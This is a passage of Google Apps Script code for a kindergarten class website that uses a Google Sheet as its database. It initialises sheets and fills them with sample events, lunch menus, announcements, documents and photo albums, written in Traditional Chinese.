      albumsSheet.getRange(2, 1, initialAlbums.length, targetHeaders.length).setValues(initialAlbums);
    } else {
      const sampleAlbums = [
        ['demo_alb_01', '健康檢查', '牙齒塗氟日口腔檢查', '2026-10_牙齒塗氟日口腔檢查', 18, 'https://images.unsplash.com/photo-1588776814546-1ffcf47267a5?auto=format&fit=crop&w=600&q=80', 'https://drive.google.com/drive/folders/1iRFAr3FZMqV-okmktipdwamjAR7WWp6d', '2026-10-23'],
        ['demo_alb_02', '幸福廚房', '幸福廚房手作生活體驗', '2026-10_幸福廚房手作生活體驗', 24, 'https://images.unsplash.com/photo-1556911220-e15b29be8c8f?auto=format&fit=crop&w=600&q=80', 'https://drive.google.com/drive/folders/1iRFAr3FZMqV-okmktipdwamjAR7WWp6d', '2026-10-07'],
        ['demo_alb_03', '親職活動', '新學期親師座談交流', '2026-08_新學期親師座談交流', 12, 'https://images.unsplash.com/photo-1577896851231-70ef18881754?auto=format&fit=crop&w=600&q=80', 'https://drive.google.com/drive/folders/1iRFAr3FZMqV-okmktipdwamjAR7WWp6d', '2026-08-27']
      ];
      albumsSheet.getRange(2, 1, sampleAlbums.length, targetHeaders.length).setValues(sampleAlbums);
    }
    albumsSheet.autoResizeColumns(1, targetHeaders.length);
    createdSheets.push('Albums');
    changed = true;
  }

  if (changed) clearAppDataCache_();
  return {
    success: true,
    created: createdSheets,
    message: createdSheets.length > 0 ? ('已成功建立工作表：' + createdSheets.join(', ')) : '工作表均已存在'
  };
}

/**
 * 每次載入前的「無破壞性」檢查：只補齊缺少的相簿相關工作表。
 * 重要：絕不在這裡自動灌入示範資料或清空任何工作表。
 * （過去 Events 只剩標題列時會自動重灌示範資料，等於活動被刪光後會被假資料覆蓋。）
 * 全新試算表的初始化只能由擁有者在試算表選單「一鍵初始化／重設資料庫」手動執行。
 */
function ensureDatabaseInitialized_() {
  const ss = getSpreadsheet_();
  if (!ss) return;

  const eventsSheet = ss.getSheetByName('Events');
  if (!eventsSheet) {
    console.warn('Events 工作表不存在：請由試算表選單「一鍵初始化／重設資料庫」手動初始化。');
  }
  ensureAlbumSheetsExist_();
}

function normalizeDateString_(val) {
  if (!val) return '';
  if (val instanceof Date) {
    return Utilities.formatDate(val, 'Asia/Taipei', 'yyyy-MM-dd');
  }
  const str = String(val).trim();
  // 若只有日期數字 1~31，補上年份月份
  if (/^\d{1,2}$/.test(str)) {
    const d = ('0' + str).slice(-2);
    return '2026-10-' + d;
  }
  return str.replace(/\//g, '-');
}

function getSheetDataAsObjects_(sheet) {
  if (!sheet) return [];
  const range = sheet.getDataRange();
  const values = range.getValues();
  if (values.length <= 1) return [];

  const headers = values[0];
  const list = [];

  for (let i = 1; i < values.length; i++) {
    const row = values[i];
    // 空行略過
    if (!row[0] && !row[1] && !row[3]) continue;

    const obj = {};
    for (let j = 0; j < headers.length; j++) {
      const header = headers[j];
      let val = row[j];
      if (val instanceof Date) {
        if (header === 'priority') {
          const epoch = new Date(1899, 11, 30);
          const diffDays = Math.round((val.getTime() - epoch.getTime()) / (24 * 60 * 60 * 1000));
          val = diffDays > 0 ? diffDays : 1;
        } else if (header === 'duration') {
          // 若儲存格被 Google Sheets 自動轉為 Date 物件，提取實際時分秒
          const h = val.getHours();
          const m = val.getMinutes();
          const s = val.getSeconds();
          if (h > 0) {
            val = (h < 10 ? '0' : '') + h + ':' + (m < 10 ? '0' : '') + m + ':' + (s < 10 ? '0' : '') + s;
          } else {
            val = (m < 10 ? '0' : '') + m + ':' + (s < 10 ? '0' : '') + s;
          }
        } else {
          val = Utilities.formatDate(val, 'Asia/Taipei', 'yyyy-MM-dd');
        }
      }
      obj[header] = val;
    }
    // 雙向別名相容：支援 calendarPrompt 與 行事曆提示
    if (obj['行事曆提示'] !== undefined && obj.calendarPrompt === undefined) {
      obj.calendarPrompt = obj['行事曆提示'];
    } else if (obj.calendarPrompt !== undefined && obj['行事曆提示'] === undefined) {
      obj['行事曆提示'] = obj.calendarPrompt;
    }
    if (obj['活動類別 (大項)'] && !obj.categoryMajor) obj.categoryMajor = obj['活動類別 (大項)'];
    if (obj['活動類別 (細項)'] && !obj.categoryMinor) obj.categoryMinor = obj['活動類別 (細項)'];
    list.push(obj);
  }
  return list;
}

function getSettingsObject_(sheet) {
  if (!sheet) return {};
  const values = sheet.getDataRange().getValues();
  const settings = {};
  for (let i = 1; i < values.length; i++) {
    const key = String(values[i][0]).trim();
    const val = values[i][1];
    if (key) {
      settings[key] = val;
    }
  }
  return settings;
}

/**
 * 一鍵初始化試算表資料庫結構與預設示範資料
 */
/**
 * 試算表選單「重設資料庫」入口：必須在試算表介面內由擁有者按下，並二次確認。
 * （從網頁／API 呼叫會因為沒有試算表 UI 而失敗，這是刻意的保護。）
 */
function menuResetDatabase() {
  const ui = SpreadsheetApp.getUi();
  const answer = ui.alert(
    '⚠️ 危險操作：重設資料庫',
    '這會「清空」Events 等工作表並寫回示範資料，現有的活動資料將消失！\n\n確定要繼續嗎？',
    ui.ButtonSet.YES_NO
  );
  if (answer !== ui.Button.YES) return;
  setupInitialDatabase_();
  ui.alert('✅ 資料庫已重設完成。');
}

// 結尾底線 = 私有函式，google.script.run 與網頁 API 都呼叫不到
function setupInitialDatabase_() {
  const ss = getSpreadsheet_();
  if (!ss) throw new Error('無法取得 Google 試算表！');

  // 1. Events 工作表
  let eventsSheet = ss.getSheetByName('Events');
  if (!eventsSheet) eventsSheet = ss.insertSheet('Events');
  eventsSheet.clear();
  eventsSheet.appendRow(['id', 'date', 'endDate', 'title', 'target', 'categoryMajor', 'categoryMinor', 'calendarPrompt', 'timeLocation', 'description', 'theme']);
  eventsSheet.getRange(1, 1, 1, 11).setFontWeight('bold').setBackground('#FEE2E2');

  const sampleEvents = [
    ['EV-01', '2026-08-03', '', '新學期開學日', '全園活動', '全園活動', '', '', '', '新學期開始，歡迎所有小朋友回到幼兒園！', '快樂上學趣'],
    ['EV-02', '2026-08-21', '', '八月壽星慶生', '全園活動', '全園活動', '', '', '', '祝福八月份小壽星生日快樂！', '快樂上學趣'],
    ['EV-03', '2026-08-25', '', '米羅 A、B、雨果班親師座談', '米羅/雨果', '親職活動', '', '', '17:00 開始', '各班親師座談，屆時視狀況調整實體或線上辦理', '快樂上學趣'],
    ['EV-04', '2026-08-26', '', '雨奧、奧斯卡、諾奧親師座談', '雨奧/奧斯卡/諾奧', '親職活動', '', '', '17:00 開始', '各班親師座談，屆時視狀況調整實體或線上辦理', '快樂上學趣'],
    ['EV-05', '2026-08-27', '', '諾貝爾 A、B、C 親師座談', '諾貝爾A班', '親職活動', '', '', '17:00 開始', '🌟 諾貝爾 A 班親師座談，誠摯邀請家長共同參與！', '快樂上學趣'],
    ['EV-06', '2026-09-07', '', '幸福廚房（米A/米B/雨果）', '米A/米B/雨果', '班級主題', '', '', '', '幸福廚房手作生活體驗', '快樂上學趣'],
    ['EV-07', '2026-09-08', '', '幸福廚房（雨奧/奧斯卡/諾奧）', '雨奧/奧斯卡/諾奧', '班級主題', '', '', '', '幸福廚房手作生活體驗', '快樂上學趣'],
    ['EV-08', '2026-09-09', '', '幸福廚房（諾C/諾B/諾A）', '諾貝爾A班', '班級主題', '', '', '', '🌟 諾 A 班今日輪到幸福廚房體驗！化身小小烘焙師！', '快樂上學趣'],
    ['EV-09', '2026-09-11', '', '九月壽星慶生', '全園活動', '全園活動', '', '', '', '九月份壽星慶祝活動', '快樂上學趣'],
    ['EV-10', '2026-09-24', '', '社區親職講座：感覺統合輕鬆練習', '全園適用', '親職講座', '', '', '19:00-21:00', '講師：潘宇賢職能治療師（菇菇老師）', '快樂上學趣'],
    ['EV-11', '2026-09-25', '2026-09-28', '中秋節／教師節連假', '全園適用', '節慶放假', '', '', '連假四日', '連假期間請注意幼兒居家安全與作息健康', '快樂上學趣'],
    ['EV-12', '2026-10-05', '', '幸福廚房（米A/米B/雨果）', '米A/米B/雨果', '班級主題', '', '', '', '幸福廚房手作生活體驗', '主題活動：人與自己／人與他人概念'],
    ['EV-13', '2026-10-06', '', '幸福廚房（雨奧/奧斯卡/諾奧）', '雨奧/奧斯卡/諾奧', '班級主題', '', '', '', '幸福廚房手作生活體驗', '主題活動：人與自己／人與他人概念'],
    ['EV-14', '2026-10-07', '', '幸福廚房（諾C/諾B/諾A）', '諾貝爾A班', '班級主題', '', '', '', '🌟 諾 A 班十月份幸福廚房手作日！', '主題活動：人與自己／人與他人概念'],
    ['EV-15', '2026-10-08', '', '十月壽星慶生會', '全園活動', '全園活動', '', '', '', '十月份小壽星慶生會，分享快樂分享愛！', '主題活動：人與自己／人與他人概念'],
    ['EV-16', '2026-10-09', '2026-10-11', '雙十節連假', '全園適用', '節慶放假', '', '', '連假三日', '國慶連續假期放假三日', '主題活動：人與自己／人與他人概念'],
    ['EV-17', '2026-10-23', '', '牙齒塗氟日 口腔保健檢查', '諾貝爾A班, 全園活動', '重要活動', '', '牙齒塗氟', '08:30 (五)', '🌟 全園定期塗氟檢查，請家長務必攜帶健保卡！未攜帶無法參加喔！', '主題活動：人與自己／人與他人概念'],
    ['EV-18', '2026-10-24', '2026-10-26', '光復節連假', '全園適用', '節慶放假', '', '', '連假三日', '光復節連續假期放假三日', '主題活動：人與自己／人與他人概念'],
    ['EV-19', '2026-11-04', '', '幸福廚房（諾C/諾B/諾A）', '諾貝爾A班', '班級主題', '', '', '', '🌟 諾 A 班十一月份幸福廚房手作活動', '主題活動：人與自己／人與他人概念'],
    ['EV-20', '2026-11-12', '', '社區親職講座：找回孩子的專注力', '全園適用', '親職講座', '', '', '19:00-21:00 (線上)', '講師：廖笙光（光光老師），歡迎家長踴躍線上參與', '主題活動：人與自己／人與他人概念'],
    ['EV-21', '2026-11-13', '', '十一月壽星慶生', '全園活動', '全園活動', '', '', '', '十一月份壽星慶祝活動', '主題活動：人與自己／人與他人概念'],
    ['EV-22', '2026-11-20', '', '緊急傷病宣導及演練 / 感恩節闖關活動', '全園活動', '全園活動', '', '', '放學時間', '宣導防護演練，放學時間舉行溫馨感恩節闖關活動！', '主題活動：人與自己／人與他人概念'],
    ['EV-23', '2026-12-02', '', '幸福廚房（諾C/諾B/諾A）', '諾貝爾A班', '班級主題', '', '', '', '🌟 諾 A 班十二月份幸福廚房體驗', '主題活動：冬令月'],
    ['EV-24', '2026-12-18', '', '十二月壽星慶生會', '全園活動', '全園活動', '', '', '', '十二月份壽星慶祝活動', '主題活動：冬令月'],
    ['EV-25', '2026-12-21', '2026-12-31', '學期高峰活動週', '全園活動', '重要活動', '', '', '全週進行', '全園學期主題高峰成果發表週', '主題活動：冬令月'],
    ['EV-26', '2026-12-25', '2026-12-27', '行憲紀念日連假', '全園適用', '節慶放假', '', '', '連假三日', '連假三日放假', '主題活動：冬令月'],
    ['EV-27', '2027-01-01', '', '元旦假期放假', '全園適用', '節慶放假', '', '', '放假一日', '新年元旦假期放假一日', '冬令月'],
    ['EV-28', '2027-01-08', '', '一月壽星慶生 / 全園性歲末活動', '全園活動', '全園活動', '', '', '一月壽星慶祝與歲末團聚溫馨活動', '冬令月'],
    ['EV-29', '2027-01-25', '2027-01-29', '全園消毒日', '全園適用', '園務消毒', '', '', '全園消毒', '學期末全園環境深層清潔與消毒作業', '冬令月']
  ];
  eventsSheet.getRange(2, 1, sampleEvents.length, 11).setValues(sampleEvents);

  // 2. Menus 工作表
  let menusSheet = ss.getSheetByName('Menus');
  if (!menusSheet) menusSheet = ss.insertSheet('Menus');
  menusSheet.clear();
  menusSheet.appendRow(['date', 'morningSnack', 'fruit', 'lunchStaple', 'lunchMain', 'lunchSide1', 'lunchSide2', 'lunchSoup', 'afternoonSnack', 'nutrients', 'note']);
  menusSheet.getRange(1, 1, 1, 11).setFontWeight('bold').setBackground('#FEF3C7');

  const sampleMenus = [
    ['2026-10-01', '紅藜雙色饅頭、米漿', '當季水果', '糙白米飯', '青椒炒雞柳', '木須炒蛋', '有機蔬菜', '玉米濃湯', '滑蛋雞肉粥', '全穀雜糧類,豆魚蛋肉類,蔬菜類,水果類', '本園未使用主管機關公告之不合格油品'],
    ['2026-10-02', '全麥吐司、黑芝麻豆漿', '當季水果', '日式和風拉麵', '有機蔬菜', '蘿蔔貢丸湯', '', '', '豆花', '全穀雜糧類,豆魚蛋肉類,蔬菜類,水果類', ''],
    ['2026-10-05', '奶皇包、黑芝麻豆漿', '當季水果', '古早味滷肉飯', '有機蔬菜', '什錦蔬菜湯', '', '', '鹹粥', '全穀雜糧類,豆魚蛋肉類,蔬菜類,水果類', ''],
    ['2026-10-06', '芋頭堅果饅頭、燕麥豆漿', '當季水果', '糙白米飯', '什錦冬粉', '番茄豆腐', '有機蔬菜', '營養蔬菜湯', '綠豆薏仁湯', '全穀雜糧類,豆魚蛋肉類,蔬菜類,水果類', ''],
    ['2026-10-07', '什錦穀片、鮮奶', '當季水果', '糙白米飯', '瓜仔肉', '蛋香大黃瓜', '有機蔬菜', '魚丸湯', '芋頭粥', '全穀雜糧類,豆魚蛋肉類,蔬菜類,水果類', ''],
    ['2026-10-08', '果醬吐司、豆漿', '當季水果', '味噌豬肉湯麵', '有機蔬菜', '', '', '', '慶生會點心', '全穀雜糧類,豆魚蛋肉類,蔬菜類,水果類', '今日十月壽星慶生會'],
    ['2026-10-12', '鮮果穀片、鮮奶', '當季水果', '美味水餃', '有機蔬菜', '紫菜蛋花湯', '', '', '薑絲魚片粥', '全穀雜糧類,豆魚蛋肉類,蔬菜類,水果類', ''],
    ['2026-10-13', '乳酪捲、黑芝麻豆漿', '當季水果', '糙白米飯', '三杯菇菇', '玉米炒蛋', '有機蔬菜', '青菜豆腐湯', '米苔目甜湯', '全穀雜糧類,豆魚蛋肉類,蔬菜類,水果類', ''],
    ['2026-10-14', '葡萄吐司、燕麥豆漿', '當季水果', '糙白米飯', '冬瓜燒肉', '開陽白菜', '有機蔬菜', '肉羹湯', '關東煮', '全穀雜糧類,豆魚蛋肉類,蔬菜類,水果類', ''],
    ['2026-10-15', '黑糖雙色饅頭、豆漿', '當季水果', '糙白米飯', '洋蔥炒雞肉', '小黃瓜炒豆腐', '有機蔬菜', '番茄蛋花湯', '地瓜西米露', '全穀雜糧類,豆魚蛋肉類,蔬菜類,水果類', ''],
    ['2026-10-16', '小菠蘿餐包、米漿', '當季水果', '茄汁豬肉燉飯', '有機蔬菜', '蒜頭雞湯', '', '', '台式米粉', '全穀雜糧類,豆魚蛋肉類,蔬菜類,水果類', ''],
    ['2026-10-19', '豆沙包、燕麥豆漿', '當季水果', '蔬菜雞肉蓋飯', '有機蔬菜', '鮮菇湯', '', '', '仙草蜜', '全穀雜糧類,豆魚蛋肉類,蔬菜類,水果類', ''],
    ['2026-10-20', '原味穀片、鮮奶', '當季水果', '糙白米飯', '塔香豆腐', '鮮菇炒時蔬', '有機蔬菜', '海帶芽湯', '香菇玉米粥', '全穀雜糧類,豆魚蛋肉類,蔬菜類,水果類', ''],
    ['2026-10-21', '奶油麵包、豆漿', '當季水果', '糙白米飯', '蔥爆雞絲', '芹香麵腸', '有機蔬菜', '香菇雞湯', '紅豆湯', '全穀雜糧類,豆魚蛋肉類,蔬菜類,水果類', ''],
    ['2026-10-22', '銀絲卷、黑芝麻豆漿', '當季水果', '糙白米飯', '糖醋里肌', '家常滷味', '有機蔬菜', '馬鈴薯蘿蔔湯', '陽春麵', '全穀雜糧類,豆魚蛋肉類,蔬菜類,水果類', ''],
    ['2026-10-23', '鹹奶油餐包、米漿', '當季水果', '日式炒烏龍', '有機蔬菜', '味噌湯', '', '', '桂圓燕麥粥', '全穀雜糧類,豆魚蛋肉類,蔬菜類,水果類', '今日塗氟檢查日'],
    ['2026-10-27', '玉米穀片、鮮奶', '當季水果', '田園蛋炒飯', '有機蔬菜', '青菜豆腐湯', '', '', '玉米香菇粥', '全穀雜糧類,豆魚蛋肉類,蔬菜類,水果類', ''],
    ['2026-10-28', '紅豆麵包、豆漿', '當季水果', '糙白米飯', '紅燒雞丁', '青蔥炒蛋', '有機蔬菜', '火腿豆腐湯', '絲瓜冬粉湯', '全穀雜糧類,豆魚蛋肉類,蔬菜類,水果類', ''],
    ['2026-10-29', '鮮奶饅頭、燕麥豆漿', '當季水果', '糙白米飯', '絞肉炒三丁', '香菇燴絲瓜', '有機蔬菜', '金針湯', '地瓜甜湯', '全穀雜糧類,豆魚蛋肉類,蔬菜類,水果類', ''],
    ['2026-10-30', '芝麻包、米漿', '當季水果', '沙茶拌麵', '有機蔬菜', '冬瓜湯', '', '', '吻仔魚粥', '全穀雜糧類,豆魚蛋肉類,蔬菜類,水果類', '']
  ];
  menusSheet.getRange(2, 1, sampleMenus.length, 11).setValues(sampleMenus);

  // 3. Spotlight 工作表
  let spSheet = ss.getSheetByName('Spotlight');
  if (!spSheet) spSheet = ss.insertSheet('Spotlight');
  spSheet.clear();
  spSheet.appendRow(['id', 'title', 'subtitle', 'imageUrl', 'mediaType', 'tags', 'bulletPoints', 'startDate', 'endDate', 'duration', 'priority', 'status']);
  spSheet.getRange(1, 1, 1, 12).setFontWeight('bold').setBackground('#CCFBF1');

  const sampleSpotlights = [
    [
      'SP-01',
      '桃子腳幼兒園 牙齒塗氟日 活動攻略圖',
      '日期：2026/10/23 (五) 08:30 起全園分班檢查',
      'https://images.unsplash.com/photo-1588776814546-1ffcf47267a5?auto=format&fit=crop&w=1200&q=80',
      'image',
      '口腔衛教,牙齒塗氟,重要提醒',
      '【衛教宣導】正確刷牙示範，養成潔牙好習慣！\n【塗氟檢查】每六個月定期口腔保健，保護小乳牙！\n【注意事項】請家長務必攜帶「健保卡」，未攜帶無法參加喔！\n【活動尾聲】守護健康小乳牙，順利完成打卡領小禮物！',
      '2026-10-01',
      '2026-10-31',
      6,
      1,
      '啟用'
    ],
    [
      'SP-02',
      '幼兒園幸福廚房手作生活體驗',
      '日期：2026/10/07 (三) 諾貝爾 A 班手作日',
      'https://images.unsplash.com/photo-1556910103-1c02745aae4d?auto=format&fit=crop&w=1200&q=80',
      'image',
      '幸福廚房,手作烘焙,生活自理',
      '【生活自理】引導幼兒親手揉捏麵糰、體驗食材變化與手作樂趣。\n【小組合作】學習分工收拾餐具與桌面，培養分享與責任感！\n【親師叮嚀】當日請幫孩子穿著輕便服裝與圍裙，準備開心化身小小烘焙師！',
      '2026-10-01',
      '2026-10-20',
      5,
      2,
      '啟用'
    ]
  ];
  spSheet.getRange(2, 1, sampleSpotlights.length, 12).setValues(sampleSpotlights);

  // 4. Docs 工作表
  let docsSheet = ss.getSheetByName('Docs');
  if (!docsSheet) docsSheet = ss.insertSheet('Docs');
  docsSheet.clear();
  docsSheet.appendRow(['id', 'fileName', 'category', 'description', 'driveFileId', 'downloadUrl', 'updatedAt']);
  docsSheet.getRange(1, 1, 1, 7).setFontWeight('bold').setBackground('#E0E7FF');

  const sampleDocs = [
    ['DOC-01', '幼兒用藥委託單.pdf', '保健用藥', '若幼兒當日需要委託老師餵藥，請家長下載列印填妥簽名後連同藥品一併交由老師。', '', 'https://drive.google.com/drive/folders/1Ie8medB2JPYdUA9LOryVnPAdko1t5rjR', '2026-09-01'],
    ['DOC-02', '115學年度(上)全園活動規劃暨親職活動行事曆.pdf', '學期行事曆', '115學年度上學期完整行事曆，包含親師座談、幸福廚房排程與各連假公告。', '', 'https://drive.google.com/drive/folders/1Ie8medB2JPYdUA9LOryVnPAdko1t5rjR', '2026-08-01'],
    ['DOC-03', '10月份營養午餐及點心菜單表.pdf', '餐飲菜單', '桃子腳幼兒園10月份每日早午點、當季水果與午餐五菜一湯明細。', '', 'https://drive.google.com/drive/folders/1Ie8medB2JPYdUA9LOryVnPAdko1t5rjR', '2026-10-01'],
    ['DOC-04', '諾貝爾A班作息與入園須知手冊.pdf', '親師手冊', '包含諾貝爾A班每日晨間作息、生活自理引導與接送注意事項。', '', 'https://drive.google.com/drive/folders/1Ie8medB2JPYdUA9LOryVnPAdko1t5rjR', '2026-08-15']
  ];
  docsSheet.getRange(2, 1, sampleDocs.length, 7).setValues(sampleDocs);

  // 5. Settings 工作表
  let setSheet = ss.getSheetByName('Settings');
  if (!setSheet) setSheet = ss.insertSheet('Settings');
  setSheet.clear();
  setSheet.appendRow(['key', 'value', 'description']);
  setSheet.getRange(1, 1, 1, 3).setFontWeight('bold').setBackground('#F3F4F6');

  const sampleSettings = [
    ['ADMIN_PASSWORD', '', '後台管理員登入密碼（初始化後請立刻手動填入新密碼；留空則任何人都無法登入後台）'],
    ['CLASS_NAME', '諾貝爾 A 班', '班級名稱'],
    ['KINDERGARTEN_NAME', '桃子腳幼兒園', '幼兒園全名'],
    ['ALBUMS_FOLDER_ID', ALBUMS_FOLDER_ID, '相簿根目錄 Google Drive 資料夾 ID'],
    ['DOCS_FOLDER_ID', DOCS_FOLDER_ID, '文件根目錄 Google Drive 資料夾 ID'],
    ['ACTIVITY_FOLDER_ID', ACTIVITY_FOLDER_ID, 'Spotlight 活動圖片 Google Drive 資料夾 ID'],
    ['ACTIVITY_FOLDER_URL', '', 'Spotlight 活動圖片 Google Drive 資料夾完整網址（可自訂）'],
    ['TICKER_MESSAGE', '🌟 歡迎來到諾貝爾 A 班！10/23 (五) 為全園牙齒塗氟日，請家長記得備妥健保卡喔！', '頂部即時公告走馬燈訊息']
  ];
  setSheet.getRange(2, 1, sampleSettings.length, 3).setValues(sampleSettings);

  // 6. AlbumCategories 工作表（相簿活動類別，可由使用者於試算表自行新增/編輯）
  let albumCatSheet = ss.getSheetByName('AlbumCategories');
  if (!albumCatSheet) albumCatSheet = ss.insertSheet('AlbumCategories');
  albumCatSheet.clear();
  albumCatSheet.appendRow(['categoryName']);
  albumCatSheet.getRange(1, 1, 1, 1).setFontWeight('bold').setBackground('#CCFBF1');
  const sampleAlbumCategories = [
    ['班級主題'],
    ['全園活動'],
    ['親職活動'],
    ['節慶活動'],
    ['幸福廚房'],
    ['健康檢查'],
    ['戶外踏訪'],
    ['日常生活']
  ];
  albumCatSheet.getRange(2, 1, sampleAlbumCategories.length, 1).setValues(sampleAlbumCategories);

  // 7. Albums 工作表（相簿資料庫紀錄）
  let albumsSheet = ss.getSheetByName('Albums');
  if (!albumsSheet) albumsSheet = ss.insertSheet('Albums');
  albumsSheet.clear();
  albumsSheet.appendRow(['id', 'category', 'title', 'folderName', 'photoCount', 'coverUrl', 'folderUrl', 'updatedAt']);
  albumsSheet.getRange(1, 1, 1, 8).setFontWeight('bold').setBackground('#CCFBF1');

  const sampleAlbums = [
    ['demo_alb_01', '健康檢查', '牙齒塗氟日口腔檢查', '牙齒塗氟日口腔檢查', 18, 'https://images.unsplash.com/photo-1588776814546-1ffcf47267a5?auto=format&fit=crop&w=600&q=80', 'https://drive.google.com/drive/folders/1iRFAr3FZMqV-okmktipdwamjAR7WWp6d', '2026-10-23'],
    ['demo_alb_02', '幸福廚房', '幸福廚房手作生活體驗', '幸福廚房手作生活體驗', 24, 'https://images.unsplash.com/photo-1556911220-e15b29be8c8f?auto=format&fit=crop&w=600&q=80', 'https://drive.google.com/drive/folders/1iRFAr3FZMqV-okmktipdwamjAR7WWp6d', '2026-10-07'],
    ['demo_alb_03', '親職活動', '新學期親師座談交流', '新學期親師座談交流', 12, 'https://images.unsplash.com/photo-1577896851231-70ef18881754?auto=format&fit=crop&w=600&q=80', 'https://drive.google.com/drive/folders/1iRFAr3FZMqV-okmktipdwamjAR7WWp6d', '2026-08-27']
  ];
  albumsSheet.getRange(2, 1, sampleAlbums.length, 8).setValues(sampleAlbums);

  // 自動調整所有欄寬
  [eventsSheet, menusSheet, spSheet, docsSheet, setSheet, albumCatSheet, albumsSheet].forEach(sh => {
    sh.autoResizeColumns(1, sh.getLastColumn());
  });

  console.log('Database initialized successfully!');
  clearAppDataCache_();
  return { success: true, message: '試算表資料庫初始化完成！' };
}
